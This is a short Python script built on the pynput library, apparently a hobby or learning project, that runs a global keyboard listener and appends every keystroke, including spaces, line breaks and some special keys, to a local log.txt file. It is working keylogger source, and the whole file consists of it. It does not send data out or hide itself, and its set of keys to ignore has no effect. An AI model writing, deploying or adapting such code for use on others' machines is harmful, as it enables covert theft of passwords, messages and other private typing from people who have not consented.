from pynput import keyboard

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd    
}

def on_press(key):
    try:
        with open("log.txt", "a", encoding="utf-8") as f:
         f.write(key.char)
    except AttributeError:
        with open ("log.txt", "a", encoding="utf-8") as f:
            match key:
                case keyboard.Key.space:
                    f.write(" ")
                case keyboard.Key.enter:
                    f.write("\n")
                case keyboard.Key.tab:
                    f.write("\t")
                case keyboard.Key.backspace:
                    f.write(" ")
                case keyboard.Key.esc:
                    f.write(" [ESC] ")
            if key in IGNORAR:
                pass
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
        